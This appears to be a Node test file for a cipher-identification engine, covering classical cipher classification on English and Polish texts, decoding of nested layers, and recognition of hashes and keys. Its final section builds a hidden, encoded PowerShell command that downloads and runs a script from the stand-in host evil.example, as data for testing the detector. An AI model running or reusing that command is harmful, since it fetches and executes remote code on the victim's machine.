// Identify engine (src/lib/analysis/identify): determinism, calibration
// thresholds on small embedded fixtures, the Polish substitution text the old
// banner mislabels, "not enough data" for short inputs, recursion bounds, hash
// and crypto-structure rows, and that every suggested operation exists.
//   node tests/identify.test.mjs
import zlib from 'node:zlib';
import { createServer } from 'vite';

const L = '../src/lib/';
const { identify, formatIdentifyReport, KNOWN_OPS } = await import(L + 'analysis/identify/index.js');
const { classifyClassical, MIN_SYMBOLS } = await import(L + 'analysis/identify/classical.js');
const { identifyLayers, MAX_DEPTH, DECODERS } = await import(L + 'analysis/identify/layers.js');
const { nextForClassical } = await import(L + 'analysis/identify/next.js');
const { MODEL } = await import(L + 'analysis/identify/model.js');
const { operations: OP_CATALOG } = await import(L + 'opCatalog.js').catch(() => ({}));
const { caesar } = await import(L + 'cipher/caesar.js');
const { vigenereEncode } = await import(L + 'cipher/vigenereEncode.js');
const { columnarEncode } = await import(L + 'cipher/columnarEncode.js');
const { playfairEncode } = await import(L + 'cipher/playfairEncode.js');
const { atbashCipher } = await import(L + 'cipher/atbashCipher.js');
const { affineCipherEncode } = await import(L + 'cipher/affineCipherEncode.js');

let pass = 0, fail = 0;
const ok = (name, cond, info = '') => { if (cond) pass++; else { fail++; console.log(`FAIL ${name}${info ? '\n   ' + info : ''}`); } };
const strip = (r) => JSON.stringify({ ...r, ms: 0 });

// Public-domain plaintext (Lewis Carroll, 1865; Henryk Sienkiewicz, 1879).
const EN = 'Alice was beginning to get very tired of sitting by her sister on the bank, and of having nothing to do: once or twice she had peeped into the book her sister was reading, but it had no pictures or conversations in it, and what is the use of a book, thought Alice without pictures or conversations? So she was considering in her own mind (as well as she could, for the hot day made her feel very sleepy and stupid), whether the pleasure of making a daisy-chain would be worth the trouble of getting up and picking the daisies, when suddenly a White Rabbit with pink eyes ran close by her.';
const PL = 'Tak mówiąc zapaliła gromnicę, a potem wziąwszy dziecko pokropiła je wodą, aż poczęło oczki mrużyć, i rzekła jeszcze: Ja ciebie krzcę w Imię Ojca i Syna, i Ducha Świętego i daję ci na przezwisko Jan, a teraz, duszo krześcijańska, idź, skądeś przyszła. Amen! Ale dusza chrześcijańska nie miała wcale ochoty iść, skąd przyszła, i opuszczać chudego ciałka; owszem, poczęła wierzgać nogami tego ciałka, jak mogła, i płakać, chociaż tak słabo i żałośnie.';
// The Janko Muzykant passage above (with more text) enciphered with a 35-letter
// Polish-alphabet substitution (cryptogram.js encryptCryptogram, lang pl, seed 7).
// The current Substitution banner calls this "Homophonic substitution (31 symbols
// for 26 letters)"; it is a 1:1 substitution over the Polish alphabet.
const PL_SUBST = 'TIŻĄBŃXWBQ, ZĘGBDVQ GÓĘĄI ZĘGUŃWBQĆ: — ŻQXYQ — ZĘSUQŻQ — YĘ BQZQŹD FQŻ SQTU ŚĄĘTFUGD, XPAŃ B SQW FUG FUŃ ODŻBUŃ, TĘXQ JPTĘ; XPA SQT FQ YQTYŃF NSUQY WUD SLOUŃĄQĆ U ZĘ ŻĘOĄĘŻBUŃXQ OL ZĘWVQĆ, AŃOL SQT ŚĄBŃGÓL SQWBŃ ĘŻZPNGUV. — OQ! — ZĘSUQŻQ ŻĄPŚQ. — Q GÓVĘZQJQ YĘ BQĄQ YĄBQ ĘGÓĄBGUĆ; ĘF U ŻĘOĄĘŻBUŃXQ FUŃ ŻĘGBŃJQ, Q — ZĘSUQŻQ — OVĘŚĘ ODŻBUŃ, GĘ GÓĘĆ U WYĄBLŚI WUD FUŃ ĘWYQFUŃ. YQJ TMSUIG BQZQŹUVQ ŚĄĘTFUGD, Q ZĘYŃT SBUISWBL ŻBUŃGJĘ ZĘJĄĘZUVQ XŃ SĘŻI, QA ZĘGBDVĘ ĘGBJU TĄPALĆ, U ĄBŃJVQ XŃWBGBŃ: — XQ GUŃOUŃ „JĄBGD” S UTUD ĘXGQ U WLFQ, U ŻPGÓQ NSUDYŃŚĘ U ŻQXD GU FQ ZĄBŃBSUWJĘ XQF, Q YŃĄQB–AŃ, ŻPWBĘ „JĄBŃNGUXQRWJQ”, UŻC, WJIŻŃN ZĄBLWBVQ. QTŃF! QŹŃ ŻPWBQ GÓĄBŃNGUXQRWJQ FUŃ TUQVQ SGQŹŃ ĘGÓĘYL UNĆ, WJIŻ ZĄ';
const fold = (s) => s.replace(/[ąćęłńóśźżĄĆĘŁŃÓŚŹŻ]/g, c => ({ ą: 'a', ć: 'c', ę: 'e', ł: 'l', ń: 'n', ó: 'o', ś: 's', ź: 'z', ż: 'z', Ą: 'A', Ć: 'C', Ę: 'E', Ł: 'L', Ń: 'N', Ó: 'O', Ś: 'S', Ź: 'Z', Ż: 'Z' })[c]);
const letters = (s) => s.toUpperCase().replace(/[^A-Z]/g, '');

// ---------------------------------------------------------------- model shape
ok('model has 10 classes', MODEL.classes.length === 10 && MODEL.K === 10);
ok('model weights have the declared sizes', MODEL.W1.length === MODEL.D * MODEL.H && MODEL.W2.length === MODEL.H * MODEL.K);
ok('temperature is in a sane range', MODEL.T >= 0.5 && MODEL.T <= 3);

// ---------------------------------------------------------------- determinism
{
  const a = await identify(vigenereEncode(EN, 'LEMON'));
  const b = await identify(vigenereEncode(EN, 'LEMON'));
  ok('identify is deterministic', strip(a) === strip(b));
  const c = classifyClassical(PL_SUBST), d = classifyClassical(PL_SUBST);
  ok('classical head is deterministic', JSON.stringify(c) === JSON.stringify(d));
}

// ---------------------------------------------------------------- calibration fixtures
{
  const fx = [
    ['plain_en', EN], ['plain_pl', PL], ['plain_pl', fold(PL)],
    ['mono', caesar(EN, 7)], ['mono', atbashCipher(EN)], ['mono', affineCipherEncode(fold(PL), 5, 8)], ['mono', PL_SUBST],
    ['periodic', vigenereEncode(EN, 'LEMONADE')], ['periodic', vigenereEncode(fold(PL), 'KLUCZ')],
    ['transposition', columnarEncode(letters(EN), 'ZEBRAS')], ['transposition', columnarEncode(letters(fold(PL)), 'OKNO')],
    ['digraphic', playfairEncode(letters(EN), 'MONARCHY')],
  ];
  let right = 0, confRight = 0, confAll = 0;
  for (const [want, text] of fx) {
    const r = classifyClassical(text);
    const top = r.hypotheses[0];
    if (top.family === want) right++;
    if (top.p >= 0.8) { confAll++; if (top.family === want) confRight++; }
    const sum = r.hypotheses.reduce((a, h) => a + h.p, 0);
    ok(`probabilities are in [0,1] (${want})`, r.hypotheses.every(h => h.p >= 0 && h.p <= 1) && sum <= 1.0001);
  }
  ok('long embedded fixtures: at least 11 of 12 right', right >= 11, `right ${right}/12`);
  ok('every answer given with p >= 0.8 is right on the fixtures', confRight === confAll, `${confRight}/${confAll}`);
  const cz = classifyClassical(caesar(EN, 7)).hypotheses[0];
  ok('Caesar sub-label with the shift', cz.sub === 'caesar' && cz.key && cz.key.shift === 7, JSON.stringify(cz));
  ok('Caesar next step undoes the shift', cz.next[0].id === 'caesar' && cz.next[0].params.shift === 19);
  const at = classifyClassical(atbashCipher(EN)).hypotheses[0];
  ok('Atbash sub-label', at.sub === 'atbash', JSON.stringify(at));
  const af = classifyClassical(affineCipherEncode(EN, 5, 8)).hypotheses[0];
  ok('affine key recovered for affine_decode', af.sub === 'affine' && af.key.a === 5 && af.key.b === 8, JSON.stringify(af.key));
  const vg = classifyClassical(vigenereEncode(EN, 'LEMON')).hypotheses[0];
  ok('Vigenere period estimated', vg.family === 'periodic' && vg.period === 5, JSON.stringify({ f: vg.family, p: vg.period }));
}

// ---------------------------------------------------------------- the Polish text the banner mislabels
{
  const r = classifyClassical(PL_SUBST);
  const top = r.hypotheses[0];
  ok('Polish substitution with diacritics is monoalphabetic', top.family === 'mono' && top.p >= 0.8, JSON.stringify(top));
  ok('...and not polyalphabetic / homophonic', !/Polyalphabetic|Homophonic/.test(top.label));
  ok('evidence carries the Polish IC references', r.evidence.icPolishDiacritics > 0.04 && r.evidence.icPolishDiacritics < 0.06);
  const pp = classifyClassical(PL);
  ok('Polish plain text recognised as Polish', pp.hypotheses[0].family === 'plain_pl', pp.hypotheses[0].family);
}

// ---------------------------------------------------------------- short texts with word spaces (banner regressions)
{
  const { SUBSTITUTION_EXAMPLES } = await import(L + 'analysis/substitutionExamples.js');
  const { encryptCryptogram } = await import(L + 'analysis/cryptogram.js');
  const { identifyBanner } = await import(L + 'analysis/identify/classical.js');
  // 1. built-in "Short aristocrat" (67 letters, pangram-like, IC 0.042): was "Polyalphabetic, period 10, 82%"
  const fox = SUBSTITUTION_EXAMPLES.find(e => e.id === 'fox').text;
  const a = classifyClassical(fox);
  ok('short aristocrat: monoalphabetic listed first', a.hypotheses[0].family === 'mono', JSON.stringify(a.hypotheses.slice(0, 2).map(h => [h.family, h.p])));
  ok('short aristocrat: no polyalphabetic verdict above 0.5', !a.hypotheses.some(h => ['periodic', 'autokey', 'digraphic', 'fractionating'].includes(h.family) && h.p > 0.5));
  ok('short aristocrat: banner is a substitution', identifyBanner(fox).kind === 'substitution');
  // 2. "twoja stara zapierdala" with a simple substitution (20 letters): was "Digraphic Playfair-type 57%"
  for (const seed of [1, 2, 3, 4, 5, 6]) {
    const t = encryptCryptogram('twoja stara zapierdala', { lang: 'en', seed }).ciphertext;
    const r = classifyClassical(t);
    ok(`20-letter Polish substitution (seed ${seed}): not digraphic / transposition`, r.status === 'ok' && !['digraphic', 'transposition', 'fractionating'].includes(r.hypotheses[0].family), JSON.stringify(r.hypotheses.slice(0, 2).map(h => [h.family, h.p])));
    ok(`20-letter Polish substitution (seed ${seed}): digraphic below 1%`, (r.hypotheses.find(h => h.family === 'digraphic') || { p: 0 }).p < 0.01);
  }
  // 3. 35-letter Atbash of the fox sentence: was "Polyalphabetic, period 5, 67%"
  const at = atbashCipher('The quick brown fox jumps over the lazy dog');
  const r3 = classifyClassical(at);
  ok('35-letter Atbash: direct-key rule wins', r3.hypotheses[0].family === 'mono' && r3.hypotheses[0].sub === 'atbash' && r3.hypotheses[0].p >= 0.9, JSON.stringify(r3.hypotheses[0]));
  // guide click-through: 20-letter cryptogram ranked "Autokey 44%" first, monoalphabetic third
  const gd = classifyClassical('RTH WAYYHH ZD DRZXX UJLP.');
  ok('20-letter guide cryptogram: monoalphabetic first, uncertain', gd.hypotheses[0].family === 'mono' && gd.uncertain, JSON.stringify(gd.hypotheses.slice(0, 3).map(h => [h.family, h.p])));
  // direct keys at short lengths (>= 8 letters)
  const c8 = classifyClassical(caesar('meet me at noon', 3));
  ok('12-letter Caesar answered by the direct-key rule', c8.status === 'ok' && c8.hypotheses[0].sub === 'caesar' && c8.hypotheses[0].key.shift === 3, JSON.stringify(c8.hypotheses[0] || c8));
  const pl8 = classifyClassical(atbashCipher('ala ma kota a kot ma ale'));
  ok('Polish Atbash, 18 letters', pl8.status === 'ok' && pl8.hypotheses[0].sub === 'atbash', JSON.stringify(pl8.hypotheses[0] || pl8));
  // a real Vigenere with word spaces still reads as periodic at length
  const vg = classifyClassical(vigenereEncode(EN, 'LEMONADE'));
  ok('spaced long Vigenere stays periodic', vg.hypotheses[0].family === 'periodic', vg.hypotheses[0].family);
}

// ---------------------------------------------------------------- short inputs
{
  const r = await identify('XQZPT LMMRA');
  ok('short input: verdict insufficient', r.verdict === 'insufficient', r.verdict);
  ok('short input: no confident family', !r.hypotheses.some(h => h.head === 'classical'));
  ok('MIN_SYMBOLS is 20', MIN_SYMBOLS === 20);
  ok('19 letters -> insufficient', classifyClassical('ABCDEFGHIJKLMNOPQRS').status === 'insufficient');
  ok('20 letters -> answered', classifyClassical('ABCDEFGHIJKLMNOPQRST').status === 'ok');
  ok('empty input -> unknown', (await identify('   ')).verdict === 'unknown');
}

// ---------------------------------------------------------------- recursion bounds
{
  let v = Buffer.from('The quick brown fox jumps over the lazy dog and runs into the forest.');
  for (let i = 0; i < 7; i++) v = Buffer.from(v.toString('base64'));
  const t0 = performance.now();
  const r = await identifyLayers(v.toString(), { budgetMs: 150 });
  ok('chain never exceeds MAX_DEPTH', MAX_DEPTH === 5 && r.chain.length <= 5, String(r.chain.length));
  ok('time budget respected', performance.now() - t0 < 1000, String(performance.now() - t0));
  const g = Buffer.from(zlib.gzipSync('{"id": 1, "name": "test", "tags": ["a", "b"]}')).toString('base64');
  const r2 = await identifyLayers(g);
  ok('base64 > gzip > JSON', r2.accepted && r2.chain.map(s => s.op).join('>') === 'base64_decode>gzip_decompress' && r2.final.kind === 'JSON', JSON.stringify(r2.chain));
  const r3 = await identifyLayers('5d41402abc4b2a76b9719d911017c592');
  ok('a bare hex digest is not "decoded"', !r3.accepted);
  const r4 = await identifyLayers(EN);
  ok('plain prose has no layers', !r4.accepted);
  const rnd = new Uint8Array(512); let x = 12345; for (let i = 0; i < rnd.length; i++) { x = (x * 1103515245 + 12345) >>> 0; rnd[i] = x >>> 24; }
  ok('random bytes have no layers', !(await identifyLayers(rnd)).accepted);
}

// ---------------------------------------------------------------- hashes and crypto structure
{
  const bc = await identify('$2b$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy');
  ok('bcrypt: password hash with cost', bc.hypotheses[0].family === 'password-hash' && /cost 10/.test(bc.hypotheses[0].label), bc.hypotheses[0].label);
  ok('bcrypt: next step checks a password', ['verify_password_hash', 'identify_hash'].includes(bc.hypotheses[0].next[0].id));
  const md = await identify('5d41402abc4b2a76b9719d911017c592');
  ok('32 hex: length family only', md.hypotheses[0].family === 'digest-length' && /several algorithms share this length/.test(md.hypotheses[0].label) && md.hypotheses[0].p <= 0.6);
  const uu = await identify('123e4567-e89b-12d3-a456-426614174000');
  ok('UUID is not a password hash', !uu.hypotheses.some(h => h.family === 'password-hash'));
  const pem = '-----BEGIN PUBLIC KEY-----\nMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEcomA4dmXPCrb53sR/GnIIRz999WX\npJ3+LmfOputw/0DEOwrwTuqMNSpgTwk4ChXtHaW9ZU+aM46ShcN1zliSNA==\n-----END PUBLIC KEY-----';
  const pk = await identify(pem);
  ok('PEM public key recognised by the structure head', pk.hypotheses[0].head === 'crypto' && pk.hypotheses[0].family === 'pkcs8', JSON.stringify(pk.hypotheses[0]));
  ok('...with a Data view suggestion', pk.hypotheses[0].next[0].kind === 'view' && pk.hypotheses[0].next[0].id === 'structured');
  const ecb = new Uint8Array(96); for (let i = 0; i < 96; i++) ecb[i] = (i % 16) * 17 + 3; // identical 16-byte blocks
  const ob = await identify(ecb);
  const o = ob.hypotheses.find(h => h.head === 'opaque');
  ok('repeated blocks are reported as an observation', o && o.evidence.repeatedBlocks === 5 && /typical when a block cipher is used without chaining/.test(o.evidence.observations[0]), JSON.stringify(ob.hypotheses[0]));
  ok('layouts are phrased as "consistent with"', o && o.evidence.layouts.every(s => /consistent with/.test(s)));
  ok('opaque rows carry no probability', o && o.p === null);
}

// ---------------------------------------------------------------- suggested operations exist
{
  let catalogIds = null;
  if (OP_CATALOG && Array.isArray(OP_CATALOG)) catalogIds = new Set(OP_CATALOG.map(o => o.id));
  if (!catalogIds) {
    const server = await createServer({ server: { middlewareMode: true, hmr: false }, logLevel: 'error', optimizeDeps: { noDiscovery: true } });
    try { const m = await server.ssrLoadModule('./src/lib/index.js'); catalogIds = new Set(m.operations.map(o => o.id)); } finally { await server.close(); }
  }
  const ids = new Set([...KNOWN_OPS, ...DECODERS.map(d => d.op)]);
  const subs = { mono: ['caesar', 'rot13', 'atbash', 'affine', 'keyword', 'polybius'], transposition: [null], periodic: ['vigenere'], autokey: [null], digraphic: ['playfair', 'hill'], fractionating: ['adfgx', 'adfgvx', 'trifid', 'bifid', 'nihilist'], homophonic: [null] };
  for (const [f, ss] of Object.entries(subs)) for (const s of ss) for (const n of nextForClassical(f, s, { shift: 3, a: 5, b: 8, polish: s === 'atbash' })) if (n.kind === 'op') ids.add(n.id);
  ids.add('atbash');
  const missing = [...ids].filter(id => !catalogIds.has(id));
  ok('every suggested operation exists in the catalogue', missing.length === 0, missing.join(', '));
}

// ---------------------------------------------------------------- report formatting
{
  const r = await identify(caesar(EN, 3));
  const rep = formatIdentifyReport(r);
  ok('report has a header and an evidence line', rep.startsWith('=== Identify ===') && /Evidence: letters=/.test(rep));
  ok('report uses plain hyphens only', !/[–—]/.test(rep));
}


// ---- PowerShell and UTF-16 text behind Base64 (regression: these were called "Homophonic substitution")
{
  const b64u16 = (t) => Buffer.from(t, 'utf16le').toString('base64');
  const SCRIPT = 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")';
  const CMD = 'powershell -nop -w hidden -enc ' + b64u16(SCRIPT);
  let r = await identify(CMD);
  let top = r.hypotheses[0] || {};
  ok('PowerShell -enc command line: top is the decode chain', top.head === 'layers' && /PowerShell EncodedCommand/.test(top.label) && /PowerShell script/.test(top.label), JSON.stringify(r.hypotheses.slice(0, 3).map(h => [h.p, h.label])));
  ok('PowerShell -enc: suggests powershell_encodedcommand_decode', JSON.stringify(top.next || []).includes('powershell_encodedcommand_decode'));
  ok('PowerShell -enc: no classical cipher hypothesis', !r.hypotheses.some(h => h.head === 'classical'), JSON.stringify(r.hypotheses.map(h => h.label)));
  ok('PowerShell -enc: preview shows the script', r.layers && r.layers.final.preview.includes('DownloadString'));
  for (const flag of ['-e', '-EncodedCommand', '/enc', '-ec']) {
    r = await identify('pwsh.exe -NoProfile ' + flag + ' ' + b64u16('Start-Process calc.exe'));
    ok('flag ' + flag + ' recognised', r.hypotheses[0] && /PowerShell EncodedCommand/.test(r.hypotheses[0].label), JSON.stringify((r.hypotheses[0] || {}).label));
  }
  r = await identify(b64u16(SCRIPT));
  top = r.hypotheses[0] || {};
  ok('bare Base64 of UTF-16LE script: Base64 chain on top', top.head === 'layers' && /^Base64 > PowerShell script/.test(top.label), JSON.stringify(r.hypotheses.slice(0, 3).map(h => [h.p, h.label])));
  ok('bare Base64 of UTF-16LE script: no classical hypothesis', !r.hypotheses.some(h => h.head === 'classical'));
  r = await identify(Buffer.from(SCRIPT).toString('base64'));
  ok('bare Base64 of UTF-8 script: Base64 chain on top', (r.hypotheses[0] || {}).head === 'layers' && /PowerShell script/.test(r.hypotheses[0].label), JSON.stringify(r.hypotheses.slice(0, 3).map(h => [h.p, h.label])));
  r = await identify(b64u16('The quick brown fox jumps over the lazy dog and then sleeps in the sun.'));
  ok('Base64 of UTF-16LE English text decodes to text', (r.hypotheses[0] || {}).head === 'layers' && /^Base64 > text/.test(r.hypotheses[0].label), JSON.stringify(r.hypotheses.slice(0, 2).map(h => [h.p, h.label])));
  // a Base64 token that decodes to nothing readable is still an encoding, never a classical cipher
  const rnd = Buffer.from(Array.from({ length: 48 }, (_, i) => (i * 197 + 91) % 256)).toString('base64');
  r = await identify(rnd);
  ok('opaque Base64 token: not a classical cipher', !r.hypotheses.some(h => h.head === 'classical') && r.hypotheses.length > 0, JSON.stringify(r.hypotheses.map(h => [h.head, h.label])));
  // real classical ciphertext is still classified as before
  r = await identify(caesar(EN.slice(0, 400), 7));
  ok('Caesar text still classical', (r.hypotheses[0] || {}).head === 'classical', JSON.stringify((r.hypotheses[0] || {}).label));
}

console.log(`\nidentify: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
